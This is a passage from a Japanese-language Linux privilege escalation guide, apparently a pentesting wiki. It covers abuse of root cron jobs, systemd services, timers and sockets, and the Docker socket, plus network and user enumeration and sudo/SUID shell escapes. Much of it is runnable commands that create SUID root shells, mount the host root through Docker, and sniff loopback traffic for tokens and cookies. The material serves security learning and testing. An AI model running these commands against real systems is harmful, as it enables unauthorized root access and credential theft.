1 分、2 分、または 5 分ごとに実行されるプロセスを探すため、プロセスを監視できます。それを利用して権限を昇格できるかもしれません。

たとえば、**1 分間、0.1 秒ごとに監視し**、**実行回数の少ないコマンド順に並べ**、最も多く実行されたコマンドを削除するには、次のようにします:

```bash
for i in $(seq 1 610); do ps -e --format cmd >> /tmp/monprocs.tmp; sleep 0.1; done; sort /tmp/monprocs.tmp | uniq -c | grep -v "\[" | sed '/^.\{200\}./d' | sort | grep -E -v "\s*[6-9][0-9][0-9]|\s*[0-9][0-9][0-9][0-9]"; rm /tmp/monprocs.tmp;
```

**こちらも使用できます:** [**pspy**](https://github.com/DominicBreuker/pspy/releases)（起動するすべてのプロセスを監視して一覧表示します）。

### <span class="translation-source-anchor" id="root-backups-that-preserve-attacker-set-mode-bits-pg_basebackup"></span>攻撃者が設定したモードビットを保持する root バックアップ（pg_basebackup）

root 所有の cron が、書き込み可能なデータベースディレクトリに対して `pg_basebackup`（または再帰的なコピー処理）を実行している場合、**SUID/SGID バイナリ**を仕込み、バックアップ先に同じモードビットのまま **root:root** として再コピーさせることができます。<sup>[[26]](#references)</sup>

一般的な調査の流れ（権限の低い DB ユーザーとして）：
- `pspy` を使って、毎分`/usr/lib/postgresql/14/bin/pg_basebackup -h /var/run/postgresql -U postgres -D /opt/backups/current/`のような処理を呼び出す root の cron を見つけます。
- ソースのクラスタ（例：`/var/lib/postgresql/14/main`）に自分が書き込めること、およびジョブ実行後に保存先（`/opt/backups/current`）の所有者が root になることを確認します。

Exploit:

```bash
# As the DB service user owning the cluster directory
cd /var/lib/postgresql/14/main
cp /bin/bash .
chmod 6777 bash

# Wait for the next root backup run (pg_basebackup preserves permissions)
ls -l /opt/backups/current/bash  # expect -rwsrwsrwx 1 root root ... bash
/opt/backups/current/bash -p    # root shell without dropping privileges
```

これは、`pg_basebackup` がクラスタのコピー時にファイルのモードビットを保持するためです。root が実行すると、保存先のファイルには**root の所有権と攻撃者が指定した SUID/SGID**が引き継がれます。権限を保持し、実行可能な場所に書き込む同様の特権付きバックアップ／コピー処理も脆弱です。

### <span class="translation-source-anchor" id="invisible-cron-jobs"></span>見えない cron ジョブ

改行文字を使わず、コメントの後に**キャリッジリターンを入れる**ことで cron ジョブを作成できます。このジョブは実行されます。例（キャリッジリターン文字に注目してください）：

```bash
#This is a comment inside a cron config file\r* * * * * echo "Surprise!"
```

この種の隠れたエントリを検出するには、制御文字を表示できるツールで cron ファイルを調べます：

```bash
cat -A /etc/crontab
cat -A /etc/cron.d/*
sed -n 'l' /etc/crontab /etc/cron.d/* 2>/dev/null
xxd /etc/crontab | head
```

## <span class="translation-source-anchor" id="services"></span>サービス

### <span class="translation-source-anchor" id="writable-service-files"></span>書き込み可能な _.service_ ファイル

書き込み可能な`.service`ファイルがあるか確認してください。可能であれば、サービスが**起動**したときに、あなたの**バックドア**を**実行**するよう**変更できます**。**再起動**時または**停止**時にも実行させられます（マシンが再起動されるまで待つ必要があるかもしれません）。\
たとえば、**`ExecStart=/tmp/script.sh`** を使って、.service ファイル内でバックドアを作成します。

### <span class="translation-source-anchor" id="writable-service-binaries"></span>書き込み可能なサービスバイナリ

サービスが実行するバイナリに**書き込み権限がある**場合、それらをバックドアに置き換えられます。サービスが再実行されると、バックドアが実行されます。

### <span class="translation-source-anchor" id="systemd-path---relative-paths"></span>systemd PATH - 相対パス

**systemd** が使用する PATH は次のコマンドで確認できます：

```bash
systemctl show-environment
```

PATH 内のいずれかのフォルダーに**書き込み**できる場合、**権限昇格**が可能なことがあります。次のようなサービス設定ファイルで**使用されている相対パス**を探してください：

```bash
ExecStart=faraday-server
ExecStart=/bin/sh -ec 'ifup --allow=hotplug %I; ifquery --state %I'
ExecStop=/bin/sh "uptux-vuln-bin3 -stuff -hello"
```

書き込み可能な systemd PATH のフォルダー内に、相対パスで指定されたバイナリと**同じ名前の** **実行可能ファイル**を作成します。サービスに脆弱なアクション（**Start**、**Stop**、**Reload**）を実行させると、**バックドアが実行されます**（通常、権限のないユーザーはサービスを開始／停止できませんが、`sudo -l`を使えるか確認してください）。

**`man systemd.service`でサービスについて詳しく確認できます。**

## <span class="translation-source-anchor" id="timers"></span>**タイマー**

**タイマー**は、名前が`**.timer**`で終わる systemd ユニットファイルで、`**.service**`ファイルやイベントを制御します。**タイマー**は cron の代替として使用できます。カレンダー時刻イベントと単調時刻イベントが組み込みでサポートされており、非同期で実行できます。

次のコマンドですべてのタイマーを列挙できます:

```bash
systemctl list-timers --all
```

### <span class="translation-source-anchor" id="writable-timers"></span>書き込み可能なタイマー

タイマーを変更できる場合、systemd.unit の既存のユニット（`.service`や`.target`など）を実行させることができます

```bash
Unit=backdoor.service
```

ドキュメントでは、Unitについて次のように説明されています:

> このタイマーの期限が切れたときに有効化するユニット。引数はユニット名で、サフィックスは「.timer」ではありません。指定しない場合、この値はタイマーユニットと同じ名前で、サフィックスだけが異なるサービスを既定値とします。（上記を参照。）有効化されるユニット名とタイマーユニット名は、サフィックス以外は同じにすることが推奨されています。

したがって、この権限を悪用するには、次のものが必要です:

- **書き込み可能なバイナリを実行している** systemdユニット（`.service`など）を見つける
- **相対パスを実行している** systemdユニットを見つけ、実行ファイルになりすますために**systemd PATH**に対する**書き込み権限**を持っていること

**`man systemd.timer`でタイマーの詳細を確認できます。**

### <span class="translation-source-anchor" id="enabling-timer"></span>**タイマーを有効にする**

タイマーを有効にするには、root権限で次を実行する必要があります:

```bash
sudo systemctl enable backu2.timer
Created symlink /etc/systemd/system/multi-user.target.wants/backu2.timer → /lib/systemd/system/backu2.timer.
```

**timer**は、`/etc/systemd/system/<WantedBy_section>.wants/<name>.timer`にシンボリックリンクを作成することで**有効化**される点に注意してください

## <span class="translation-source-anchor" id="sockets"></span>ソケット

Unixドメインソケット（UDS）を使用すると、クライアント・サーバーモデルにおいて、同一または異なるマシン上の**プロセス間通信**が可能になります。コンピューター間の通信には標準のUnixディスクリプタファイルを使用し、`.socket`ファイルで設定します。<sup>[[14]](#references)</sup>

ソケットは`.socket`ファイルを使用して設定できます。

**`man systemd.socket`でソケットの詳細を確認できます。** このファイルでは、いくつかの興味深いパラメーターを設定できます:

- `ListenStream`, `ListenDatagram`, `ListenSequentialPacket`, `ListenFIFO`, `ListenSpecial`, `ListenNetlink`, `ListenMessageQueue`, `ListenUSBFunction`: これらのオプションはそれぞれ異なりますが、まとめると、ソケットが**どこで待ち受けるか**（AF_UNIXソケットファイルのパス、待ち受けるIPv4/6アドレスやポート番号など）を示します
- `Accept`: ブール値を指定します。**true**の場合、着信接続ごとに**サービスインスタンスが起動され**、接続ソケットのみが渡されます。**false**の場合、待ち受けソケット自体がすべて**起動したサービスユニットに渡され**、すべての接続に対してサービスユニットが1つだけ起動します。この値は、データグラムソケットとFIFOでは無視されます。これらの場合、1つのサービスユニットがすべての着信トラフィックを無条件に処理します。**既定値はfalse**です。パフォーマンス上の理由から、新しいデーモンは`Accept=no`に適した方法でのみ作成することが推奨されます。
- `ExecStartPre`、`ExecStartPost`: 1つ以上のコマンドラインを指定します。これらは、待ち受け**ソケット**/FIFOが作成されてバインドされる**前**または**後**に、それぞれ**実行されます**。コマンドラインの最初のトークンは絶対ファイル名で、その後にプロセスの引数を続ける必要があります。
- `ExecStopPre`、`ExecStopPost`：追加の**コマンド**で、待ち受け用のものが**実行される前**、または**後** **ソケット**/FIFO はそれぞれ**閉じられ**、削除されます。
- `Service`：**着信トラフィック**に対して**起動する** **サービス**ユニット名を指定します。この設定はAccept=noのソケットでのみ使用できます。デフォルトでは、ソケットと同じ名前のサービス（サフィックスは置き換えられます）が指定されます。ほとんどの場合、このオプションを使う必要はありません。

### <span class="translation-source-anchor" id="writable-socket-files"></span>書き込み可能な.socketファイル

**書き込み可能な** `.socket`ファイルが見つかった場合、`[Socket]`セクションの先頭に`ExecStartPre=/home/kali/sys/backdoor`のような行を**追加**できます。すると、ソケットが作成される前にバックドアが実行されます。そのため、**おそらくマシンが再起動されるまで待つ必要があります。**\
_システムがそのソケットファイルの設定を使用していなければ、バックドアは実行されないことに注意してください_

### <span class="translation-source-anchor" id="socket-activation--writable-unit-path-create-missing-service"></span>ソケットアクティベーション＋書き込み可能なユニットパス（不足しているサービスを作成）

影響の大きい設定ミスとして、次のものもあります。

- `Accept=no`のソケットユニット`Service=<name>.service`
- 参照先のサービスユニットが存在しない
- 攻撃者が`/etc/systemd/system`（または別のユニット検索パス）に書き込める

この場合、攻撃者は`<name>.service`を作成し、ソケットにトラフィックを送ることで、systemdに新しいサービスをrootとして読み込ませて実行させることができます。

簡単な流れ：

```bash
systemctl cat vuln.socket
# [Socket]
# Accept=no
# Service=vuln.service
```

```bash
cat >/etc/systemd/system/vuln.service <<'EOF'
[Service]
Type=oneshot
ExecStart=/bin/bash -c 'cp /bin/bash /var/tmp/rootbash && chmod 4755 /var/tmp/rootbash'
EOF
nc -q0 127.0.0.1 9999
/var/tmp/rootbash -p
```

### <span class="translation-source-anchor" id="writable-sockets"></span>書き込み可能なソケット

**書き込み可能なソケットを見つけた**場合（_ここではUnixソケットの話であり、設定用の`.socket`ファイルのことではありません_）、そのソケットと**通信できる**ため、脆弱性を悪用できる可能性があります。

### <span class="translation-source-anchor" id="enumerate-unix-sockets"></span>Unixソケットの列挙

```bash
netstat -a -p --unix
```

### <span class="translation-source-anchor" id="raw-connection"></span>生の接続

```bash
#apt-get install netcat-openbsd
nc -U /tmp/socket  #Connect to UNIX-domain stream socket
nc -uU /tmp/socket #Connect to UNIX-domain datagram socket

#apt-get install socat
socat - UNIX-CLIENT:/dev/socket #connect to UNIX-domain socket, irrespective of its type
```

**悪用例：**


{{#ref}}
../../network-information/socket-command-injection.md
{{#endref}}

### <span class="translation-source-anchor" id="http-sockets"></span>HTTPソケット

HTTPリクエストを**待ち受けているソケット**がある場合もあります（_.socketファイルではなく、Unixソケットとして機能するファイルの話です_）。次の方法で確認できます。

```bash
curl --max-time 2 --unix-socket /path/to/socket/file http://localhost/
```

ソケットがHTTPリクエストに**応答する**場合、そのソケットと**通信して**、脆弱性を**悪用できる**可能性があります。

### <span class="translation-source-anchor" id="writable-docker-socket"></span>書き込み可能なDockerソケット

Dockerソケットは、多くの場合`/var/run/docker.sock`にあり、適切に保護すべき重要なファイルです。デフォルトでは、`root`ユーザーと`docker`グループのメンバーが書き込み可能です。このソケットへの書き込みアクセス権を持っていると、権限昇格につながる可能性があります。ここでは、その方法の概要と、Docker CLIが利用できない場合の代替手段を説明します。

#### <span class="translation-source-anchor" id="privilege-escalation-with-docker-cli"></span>**Docker CLIを使った権限昇格**

Dockerソケットへの書き込みアクセス権がある場合、次のコマンドを使って権限を昇格できます。<sup>[[15]](#references)</sup>

```bash
docker -H unix:///var/run/docker.sock run -v /:/host -it ubuntu chroot /host /bin/bash
docker -H unix:///var/run/docker.sock run -it --privileged --pid=host debian nsenter -t 1 -m -u -n -i sh
```

これらのコマンドを使うと、ホストのファイルシステムにrootレベルでアクセスできるコンテナを実行できます。

#### <span class="translation-source-anchor" id="using-docker-api-directly"></span>**Docker APIを直接使用する**

Docker CLIを利用できない場合でも、Unixソケット経由で生のHTTP通信を行うことで、Dockerソケットを悪用できます。最も確実な手順は次のとおりです。

- ホストのrootをバインドマウントした、長時間稼働するヘルパーコンテナを作成する
- それを起動する
- そのヘルパー内に`exec`インスタンスを作成する
- `exec`インスタンスを起動し、API経由で出力を読み取る

**Dockerイメージを一覧表示する**

```bash
curl --unix-socket /var/run/docker.sock http://localhost/images/json
```

**ヘルパーコンテナを作成して起動する**

```bash
HELPER=helper

curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Image":"alpine:3.20","Cmd":["sleep","99999"],"HostConfig":{"Binds":["/:/host"]}}' \
  "http://localhost/v1.47/containers/create?name=${HELPER}"

curl --unix-socket /var/run/docker.sock \
  -X POST "http://localhost/v1.47/containers/${HELPER}/start"
```

**execインスタンスを作成する**

```bash
EXEC_ID=$(
  curl -s --unix-socket /var/run/docker.sock \
    -H "Content-Type: application/json" \
    -d '{"AttachStdout":true,"AttachStderr":true,"Tty":true,"Cmd":["sh","-lc","find /host/root -maxdepth 1 -type f"]}' \
    "http://localhost/v1.47/containers/${HELPER}/exec" \
  | tr -d '\n' \
  | sed -n 's/.*"Id":"\([^"]*\)".*/\1/p'
)
```

**execインスタンスを起動して出力を読み取る**

```bash
curl --unix-socket /var/run/docker.sock \
  -H "Content-Type: application/json" \
  -d '{"Detach":false,"Tty":true}' \
  "http://localhost/v1.47/exec/${EXEC_ID}/start"
```

この方法は通常、`socat`や`nc -U`を使って`attach`を手動で操作しようとするよりも堅牢です。`/:/host`を使ってヘルパーを作成できれば、追加の`exec`インスタンスを使って`/host/root/...`などのファイルを読み取ったり、`/host/root/.ssh`にSSHキーを追加したり、ホストの起動ファイルを変更したりできます。

### <span class="translation-source-anchor" id="others"></span>その他

**`docker`グループに所属している**ためにdockerソケットへの書き込み権限がある場合、[**権限を昇格する方法はほかにもあります**](../../user-information/interesting-groups-linux-pe/index.html#docker-group)。もし[**docker APIがポートで待ち受けている**場合、それを侵害できる可能性もあります](../../../network-services-pentesting/2375-pentesting-docker.md#compromising)。

以下で、**コンテナから脱出したり、コンテナランタイムを悪用して権限を昇格させたりするその他の方法**をご確認ください：


{{#ref}}
../../containers-namespaces/container-security/
{{#endref}}

## <span class="translation-source-anchor" id="containerd-ctr-privilege-escalation"></span>Containerd（ctr）の権限昇格

**`ctr`** コマンドを使用できることがわかった場合は、**権限昇格に悪用できる可能性があるため**、次のページをお読みください：


{{#ref}}
../../containers-namespaces/containerd-ctr-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="runc-privilege-escalation"></span>**RunC**の権限昇格

**`runc`** コマンドを使用できることがわかった場合は、**権限昇格に悪用できる可能性があるため**、次のページを読んでください：


{{#ref}}
../../containers-namespaces/runc-privilege-escalation.md
{{#endref}}

## **D-Bus**

D-Busは、アプリケーションが効率的に相互通信し、データを共有できるようにする高度な**プロセス間通信（IPC）システム**です。最新のLinuxシステムを念頭に設計されており、さまざまな形式のアプリケーション通信に対応する堅牢なフレームワークを提供します。<sup>[[16]](#references)</sup>

このシステムは汎用性が高く、プロセス間のデータ交換を強化する基本的なIPCをサポートしており、**拡張されたUNIXドメインソケット**に似ています。さらに、イベントやシグナルのブロードキャストを支援し、システムコンポーネント間のシームレスな統合を促進します。たとえば、Bluetoothデーモンから着信を知らせるシグナルを受け取ると、音楽プレーヤーがミュートになり、ユーザー体験が向上します。また、D-Busはリモートオブジェクトシステムをサポートしており、アプリケーション間のサービス要求やメソッド呼び出しを簡素化し、従来は複雑だった処理を効率化します。

D-Busは**許可／拒否モデル**で動作し、一致するポリシールールの累積的な効果に基づいて、メッセージの権限（メソッド呼び出し、シグナルの送信など）を管理します。これらのポリシーはバスとのやり取りを指定し、その権限を悪用することで権限昇格を可能にする場合があります。

`/etc/dbus-1/system.d/wpa_supplicant.conf`にあるこのようなポリシーの例を示します。このポリシーでは、rootユーザーが`fi.w1.wpa_supplicant1`を所有し、そこへメッセージを送信し、そこからメッセージを受信する権限が詳述されています。

ユーザーまたはグループが指定されていないポリシーはすべてに適用されます。一方、「default」コンテキストのポリシーは、ほかの個別ポリシーで対象になっていないすべてに適用されます。

```xml
<policy user="root">
    <allow own="fi.w1.wpa_supplicant1"/>
    <allow send_destination="fi.w1.wpa_supplicant1"/>
    <allow send_interface="fi.w1.wpa_supplicant1"/>
    <allow receive_sender="fi.w1.wpa_supplicant1" receive_type="signal"/>
</policy>
```

**D-Bus通信の列挙方法と悪用方法はこちら：**


{{#ref}}
../../processes-crontab-systemd-dbus/d-bus-enumeration-and-command-injection-privilege-escalation.md
{{#endref}}

## <span class="translation-source-anchor" id="network"></span>**ネットワーク**

ネットワークを列挙して、マシンがどの位置にあるのかを把握するのは、いつでも興味深いことです。

### <span class="translation-source-anchor" id="generic-enumeration"></span>一般的な列挙

```bash
#Hostname, hosts and DNS
cat /etc/hostname /etc/hosts /etc/resolv.conf
dnsdomainname

#NSS resolution order (hosts file vs DNS)
grep -E '^(hosts|networks):' /etc/nsswitch.conf
getent hosts localhost

#Content of /etc/inetd.conf & /etc/xinetd.conf
cat /etc/inetd.conf /etc/xinetd.conf

#Interfaces
cat /etc/networks
(ifconfig || ip a)
(ip -br addr || ip addr show)

#Routes and policy routing (pivot paths)
ip route
ip -6 route
ip rule
ip route get 1.1.1.1

#L2 neighbours
(arp -e || arp -a || ip neigh)

#Neighbours
(arp -e || arp -a)
(route || ip n)

#L2 topology (VLANs/bridges/bonds)
ip -d link
bridge link 2>/dev/null

#Network namespaces (hidden interfaces/routes in containers)
ip netns list 2>/dev/null
ls /var/run/netns/ 2>/dev/null
nsenter --net=/proc/1/ns/net ip a 2>/dev/null

#Iptables rules
(timeout 1 iptables -L 2>/dev/null; cat /etc/iptables/* | grep -v "^#" | grep -Pv "\W*\#" 2>/dev/null)

#nftables and firewall wrappers (modern hosts)
sudo nft list ruleset 2>/dev/null
sudo nft list ruleset -a 2>/dev/null
sudo ufw status verbose 2>/dev/null
sudo firewall-cmd --state 2>/dev/null
sudo firewall-cmd --list-all 2>/dev/null

#Forwarding / asymmetric routing / conntrack state
sysctl net.ipv4.ip_forward net.ipv6.conf.all.forwarding net.ipv4.conf.all.rp_filter 2>/dev/null
sudo conntrack -L 2>/dev/null | head -n 20

#Files used by network services
lsof -i
```

有効な`/etc/inetd.conf`エントリによって、GNU Inetutilsの`telnetd`がroot権限で実行されている場合は、ポートがループバックにのみバインドされている場合でも、設定されたバイナリのバージョンとローカルのリスナーを確認してください。GNU Inetutils 1.9.3から2.7には、クライアントが指定した`USER`が`login -f`に渡される[Telnet認証のバイパス](https://seclists.org/oss-sec/2026/q1/89)がありました（CVE-2026-24061）。プロセス名やバージョン文字列は兆候にすぎません。公開状態と判断する前に、ベンダーのパッチ適用状況と実際のデーモンを確認してください。詳しくは[Telnetガイド](../../../network-services-pentesting/pentesting-telnet.md)をご覧ください。

### <span class="translation-source-anchor" id="outbound-filtering-quick-triage"></span>送信トラフィックのフィルタリング：迅速な一次調査

ホスト上でコマンドを実行できるのにコールバックが失敗する場合は、DNS、トランスポート、プロキシ、ルートの各フィルタリングを手早く切り分けてください。

```bash
# DNS over UDP and TCP (TCP fallback often survives UDP/53 filters)
dig +time=2 +tries=1 @1.1.1.1 google.com A
dig +tcp +time=2 +tries=1 @1.1.1.1 google.com A

# Common outbound ports
for p in 22 25 53 80 443 587 8080 8443; do nc -vz -w3 example.org "$p"; done

# Route/path clue for 443 filtering
sudo traceroute -T -p 443 example.org 2>/dev/null || true

# Proxy-enforced environments and remote-DNS SOCKS testing
env | grep -iE '^(http|https|ftp|all)_proxy|no_proxy'
curl --socks5-hostname <ip>:1080 https://ifconfig.me
```

### <span class="translation-source-anchor" id="open-ports"></span>開いているポート

アクセスする前にやり取りできなかった、マシン上で実行中のネットワークサービスを必ず確認してください。

```bash
(netstat -punta || ss --ntpu)
(netstat -punta || ss --ntpu) | grep "127.0"
ss -tulpn
#Quick view of local bind addresses (great for hidden/isolated interfaces)
ss -tulpn | awk '{print $5}' | sort -u
```

バインド先に基づいてリスナーを分類します：

- `0.0.0.0` / `[::]`：ローカルのすべてのインターフェースで公開されています。
- `127.0.0.1` / `::1`：ローカル限定（トンネル／ポートフォワーディングに適している）。
- 特定の内部 IP（例：`10.x`、`172.16/12`、`192.168.x`、`fe80::`）：通常、内部セグメントからのみ到達可能。

### <span class="translation-source-anchor" id="local-only-service-triage-workflow"></span>ローカル限定サービスのトリアージ手順

ホストを侵害すると、`127.0.0.1` にバインドされたサービスに、初めてシェルからアクセスできることがよくあります。手早く確認する手順は次のとおりです。

```bash
# 1) Find local listeners
ss -tulnp

# 2) Discover open localhost TCP ports
nmap -Pn --open -p- 127.0.0.1

# 3) Fingerprint only discovered ports
nmap -Pn -sV -p <ports> 127.0.0.1

# 4) Manually interact / banner grab
nc 127.0.0.1 <port>
printf 'HELP\r\n' | nc 127.0.0.1 <port>
```

### <span class="translation-source-anchor" id="linpeas-as-a-network-scanner-network-only-mode"></span>ネットワークスキャナーとしての LinPEAS（ネットワーク専用モード）

ローカルの PE チェックに加えて、linPEAS は対象を絞ったネットワークスキャナーとして実行できます。`$PATH` 内で利用可能なバイナリ（通常は `fping`、`ping`、`nc`、`ncat`）を使用し、ツールをインストールすることはありません。

```bash
# Auto-discover subnets + hosts + quick ports
./linpeas.sh -t

# Host discovery in CIDR
./linpeas.sh -d 10.10.10.0/24

# Host discovery + custom ports
./linpeas.sh -d 10.10.10.0/24 -p 22,80,443

# Scan one IP (default/common ports)
./linpeas.sh -i 10.10.10.20

# Scan one IP with selected ports
./linpeas.sh -i 10.10.10.20 -p 21,22,80,443
```

`-d`、`-p`、または `-i` を `-t` なしで指定すると、linPEAS は純粋なネットワークスキャナーとして動作し、残りの権限昇格チェックをスキップします。

### <span class="translation-source-anchor" id="sniffing"></span>スニッフィング

トラフィックをスニッフィングできるか確認しましょう。可能であれば、認証情報を取得できる場合があります。

```
timeout 1 tcpdump
```

手早く実用的な確認方法：

```bash
#Can I capture without full sudo?
which dumpcap && getcap "$(which dumpcap)"

#Find capture interfaces
tcpdump -D
ip -br addr
```

ループバック（`lo`）は、内部限定サービスがトークン／Cookie／認証情報をそこで公開していることが多いため、侵害後の調査で特に有用です。

```bash
sudo tcpdump -i lo -s 0 -A -n 'tcp port 80 or 8000 or 8080' \
  | egrep -i 'authorization:|cookie:|set-cookie:|x-api-key|bearer|token|csrf'
```

まずキャプチャし、後で解析する：

```bash
sudo tcpdump -i any -s 0 -n -w /tmp/capture.pcap
tshark -r /tmp/capture.pcap -Y http.request \
  -T fields -e frame.time -e ip.src -e http.host -e http.request.uri
```

## <span class="translation-source-anchor" id="users"></span>ユーザー

### <span class="translation-source-anchor" id="generic-enumeration-1"></span>一般的な列挙

自分が**誰**で、どのような**権限**を持っているか、システム上にどのような**ユーザー**がいるか、どのユーザーが**ログイン**でき、誰が**root 権限：** を持っているかを確認します。

```bash
#Info about me
id || (whoami && groups) 2>/dev/null
#List all users
cat /etc/passwd | cut -d: -f1
#List users with console
cat /etc/passwd | grep "sh$"
#List superusers
awk -F: '($3 == "0") {print}' /etc/passwd
#Currently logged users
who
w
#Only usernames
users
#Login history
last | tail
#Last log of each user
lastlog2 2>/dev/null || lastlog

#List all users and their groups
for i in $(cut -d":" -f1 /etc/passwd 2>/dev/null);do id $i;done 2>/dev/null | sort
#Current user PGP keys
gpg --list-keys 2>/dev/null
```

### <span class="translation-source-anchor" id="big-uid"></span>大きな UID

一部の Linux バージョンには、**UID > INT_MAX** のユーザーが権限を昇格できるバグがありました。詳細はこちら：[こちら](https://gitlab.freedesktop.org/polkit/polkit/issues/74)、[こちら](https://github.com/mirchr/security-research/blob/master/vulnerabilities/CVE-2018-19788.sh)、および[こちら](https://twitter.com/paragonsec/status/1071152249529884674)。<sup>[[33]](#references)[[34]](#references)[[35]](#references)</sup>\
次のコマンドで**悪用**します：**`systemd-run -t /bin/bash`**

### <span class="translation-source-anchor" id="groups"></span>グループ

root 権限を与える可能性のある**グループに所属しているか**確認します。


{{#ref}}
../../user-information/interesting-groups-linux-pe/
{{#endref}}

### <span class="translation-source-anchor" id="clipboard"></span>クリップボード

クリップボード内に何か興味深い情報があるか確認します（可能な場合）。

```bash
if [ `which xclip 2>/dev/null` ]; then
    echo "Clipboard: "`xclip -o -selection clipboard 2>/dev/null`
    echo "Highlighted text: "`xclip -o 2>/dev/null`
  elif [ `which xsel 2>/dev/null` ]; then
    echo "Clipboard: "`xsel -ob 2>/dev/null`
    echo "Highlighted text: "`xsel -o 2>/dev/null`
  else echo "Not found xsel and xclip"
  fi
```

### <span class="translation-source-anchor" id="password-policy"></span>パスワードポリシー

```bash
grep "^PASS_MAX_DAYS\|^PASS_MIN_DAYS\|^PASS_WARN_AGE\|^ENCRYPT_METHOD" /etc/login.defs
```

### <span class="translation-source-anchor" id="known-passwords"></span>既知のパスワード

環境内の**パスワードを知っている**場合、そのパスワードを使って**各ユーザーとしてログインを試みてください**。

### <span class="translation-source-anchor" id="su-brute"></span>suによるブルートフォース

大量のログを残すことを気にせず、コンピューターに`su`と`timeout`のバイナリがある場合は、[su-bruteforce](https://github.com/carlospolop/su-bruteforce)を使ってユーザーへのブルートフォースを試すことができます。\
[**Linpeas**](https://github.com/carlospolop/privilege-escalation-awesome-scripts-suite)も`-a`パラメーターを指定すると、ユーザーへのブルートフォースを試みます。

## <span class="translation-source-anchor" id="writable-path-abuses"></span>書き込み可能なPATHの悪用

### <span class="translation-source-anchor" id="path-1"></span>$PATH

$PATH内のフォルダーに**書き込み可能**な場合、別のユーザー（理想的にはroot）が実行するコマンドの名前を付けて、書き込み可能なフォルダー内に**バックドアを作成する**ことで、権限を昇格できる可能性があります。（理想的にはroot）によって実行されるコマンドが、$PATH内で書き込み可能なフォルダーより**前にあるフォルダーから読み込まれない**ことが条件です。

### <span class="translation-source-anchor" id="sudo-and-suid"></span>SUDOとSUID

sudoを使って一部のコマンドを実行できる場合や、コマンドにSUIDビットが設定されている場合があります。次のコマンドで確認してください：

```bash
sudo -l #Check commands you can execute with sudo
find / -perm -4000 2>/dev/null #Find all SUID binaries
```

**予想外のコマンドによって、ファイルの読み取りや書き込み、さらにはコマンドの実行が可能になる**ことがあります。<sup>[[8]](#references)</sup>たとえば：

```bash
sudo awk 'BEGIN {system("/bin/sh")}'
sudo find /etc -exec sh -i \;
sudo tcpdump -n -i lo -G1 -w /dev/null -z ./runme.sh
sudo tar c a.tar -I ./runme.sh a
ftp>!/bin/sh
less>! <shell_comand>
```

### NOPASSWD

sudoの設定によっては、ユーザーがパスワードを知らなくても、別のユーザーの権限でコマンドを実行できる場合があります。

```
$ sudo -l
User demo may run the following commands on crashlab:
    (root) NOPASSWD: /usr/bin/vim
```

この例では、ユーザー`demo`は`root`として`vim`を実行できます。rootのディレクトリにSSHキーを追加するか、`sh`を呼び出せば、簡単にシェルを取得できます。

```
sudo vim -c '!sh'
```

### <span class="translation-source-anchor" id="unquoted-bash-comparison-in-a-sudo-script"></span>sudoスクリプト内の、引用符で囲まれていないBashの比較

Bashでは、`[[ "$protected" == $candidate ]]`の右辺はパターンとして扱われます。root権限で実行可能なsudoスクリプトが、呼び出し元によって制御されるファイルから`candidate`を設定する場合、`prefix*`のような値が保護対象の文字列の先頭部分に一致することがあります。その場合、成功時とエラー時で処理経路が異なると、プレフィックスオラクルが露呈する可能性があります。文字列をそのまま比較する場合は、右辺を引用符で囲んでください（`[[ "$protected" == "$candidate" ]]`）。引用符で囲まれていない比較を悪用可能と判断する前に、実際のsudo引数、入力の由来、外部から観測できる分岐の挙動を確認してください。[GNU Bashのマニュアル](https://www.gnu.org/software/bash/manual/html_node/Conditional-Constructs.html)では、このパターンの動作が定義されています。

### <span class="translation-source-anchor" id="prusaslicer-project-files-under-sudo"></span>sudoで実行されるPrusaSlicerプロジェクトファイル

`prusaslicer` または `prusa-slicer` に対する、制限のない root 権限で実行可能な sudo 許可は、呼び出し元がスライス対象の `.3mf` プロジェクトを選べる場合、精査する必要があります。プロジェクトには、G-code のエクスポート時に実行される後処理スクリプトを含めることができます。細工されたプロジェクトは、PrusaSlicer 2.6.1 以前でコマンドを実行できる可能性があります（[CVE-2023-47268](https://security-tracker.debian.org/tracker/CVE-2023-47268)）。権限境界に到達できると結論付ける前に、実効 sudo ルール、バイナリのバージョンとベンダーのパッチ、プロジェクトの入手元、および該当するエクスポート処理が実行されるかを確認してください。固定されたプロジェクト引数や実効的な `NOEXEC` ポリシーによって、結果が変わることがあります。スライサーがインストールされていることを確認しただけでは、権限昇格の経路があるとは言えません。

### SETENV

このディレクティブを使うと、何かを実行する際にユーザーが**環境変数を設定**できます。

```bash
$ sudo -l
User waldo may run the following commands on admirer:
    (ALL) SETENV: /opt/scripts/admin_tasks.sh
```

この例は、**HTB の Admirer マシンをもとにしたもの**で、スクリプトを root として実行する際に任意の Python ライブラリを読み込ませる**PYTHONPATH の乗っ取り**に対して**脆弱**でした。

```bash
sudo PYTHONPATH=/dev/shm/ /opt/scripts/admin_tasks.sh
```

### <span class="translation-source-anchor" id="writable-__pycache__--pyc-poisoning-in-sudo-allowed-python-imports"></span>sudo で許可された Python のインポートにおける、書き込み可能な `__pycache__` / `.pyc` の汚染

**sudo で実行を許可された Python スクリプト**が、パッケージディレクトリに**書き込み可能な `__pycache__`** があるモジュールをインポートする場合、キャッシュされた `.pyc` を置き換え、次回のインポート時に特権ユーザーとしてコードを実行できる可能性があります。<sup>[[30]](#references)</sup>

- 仕組み：
  - CPython はバイトコードのキャッシュを `__pycache__/module.cpython-<ver>.pyc`.<sup>[[31]](#references)</sup> に保存します。
  - インタープリターは**ヘッダー**（マジック値と、ソースに関連付けられたタイムスタンプ／ハッシュのメタデータ）を検証した後、そのヘッダーの後に格納されている marshal 化されたコードオブジェクトを実行します。
  - ディレクトリが書き込み可能で、キャッシュファイルを**削除して再作成**できるなら、root 所有で書き込み不可の `.pyc` であっても置き換えられます。
- 典型的な流れ：
  - `sudo -l` に、root として実行できる Python スクリプトまたはラッパーが表示されます。
  - そのスクリプトは、`/opt/app/`、`/usr/local/lib/...` などからローカルモジュールをインポートします。
  - インポートされるモジュールの `__pycache__` ディレクトリは、あなたのユーザーまたは全ユーザーが書き込み可能です。

簡単な調査：

```bash
sudo -l
find / -type d -name __pycache__ -writable 2>/dev/null
find / -type f -path '*/__pycache__/*.pyc' -ls 2>/dev/null
```

特権スクリプトを調べられる場合は、インポートされるモジュールとそのキャッシュパスを特定します。<sup>[[32]](#references)</sup>

```bash
grep -R "^import \\|^from " /opt/target/ 2>/dev/null
python3 - <<'PY'
import importlib.util
